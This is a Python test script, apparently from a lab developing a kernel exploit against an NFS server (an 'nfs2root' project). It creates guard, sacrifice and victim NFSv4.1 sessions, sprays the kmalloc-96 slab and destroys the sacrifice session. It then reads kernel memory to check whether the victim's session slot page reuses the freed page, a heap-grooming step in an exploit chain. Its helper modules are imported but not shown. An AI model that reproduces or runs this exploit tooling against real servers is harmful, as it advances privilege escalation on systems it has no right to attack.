#!/usr/bin/env python3
"""sac_test: kcore check of the sacrifice-recycle mechanism.

Creates guard -> sacrifice -> DESTROY -> victim on one client and reports the
slot-page addresses and the state of the sacrifice page after the destroy.
"""
import os
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
os.environ["TF_KC"] = "1"
os.environ.setdefault("TF_QUIET", "1")
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, "/home/lab/nfs2root/experiments")
import tf2_endgame2 as T   # noqa: E402
import zf_exploit3 as Z    # noqa: E402
import chain2 as C2        # noqa: E402

K = T.KCX


def pinfo(pg):
    p = K.page(pg) or {}
    return p


def sspg(sid):
    sl = K.sess(sid)
    if not sl:
        return None, None
    return sl, K.q(sl + 176) & ~0xFFF


def main():
    ch = T._new_chain()
    ch.fill96(why="sac")
    import tf2_chain as TC
    print("[sac] slab96=%r" % (TC.slabinfo().get("kmalloc-96"),), flush=True)
    g, _c, _r = ch.cn.create_session(Z.MAXRESP_CACHED, 42, "guard")
    _gsl, gpg = sspg(g)
    print("[sac] guard  pg=%#x %r" % (gpg, pinfo(gpg)), flush=True)
    s, _c, _r = ch.cn.create_session(Z.MAXRESP_CACHED, 42, "sac")
    ssl, spg = sspg(s)
    print("[sac] sac    pg=%#x %r" % (spg, pinfo(spg)), flush=True)
    st, body, _f = ch.cn.call([C2.op_destroy_session(s)], label="sacdestroy")
    print("[sac] destroy st=%s" % (Z.status_name(st),), flush=True)
    print("[sac] sac pg after destroy %r" % (pinfo(spg),), flush=True)
    v, _c, _r = ch.cn.create_session(Z.MAXRESP_CACHED, 42, "vic")
    vsl, vpg = sspg(v)
    print("[sac] victim pg=%#x %r" % (vpg, pinfo(vpg)), flush=True)
    print("[sac] victim==sac? %s  victim==sac+1? %s  victim==sac-1? %s" %
          (vpg == spg, vpg == spg + 0x1000, vpg == spg - 0x1000), flush=True)
    print("[sac] sac pg now %r" % (pinfo(spg),), flush=True)
    T._drop_chain(ch)
    return 0


if __name__ == "__main__":
    sys.exit(main())
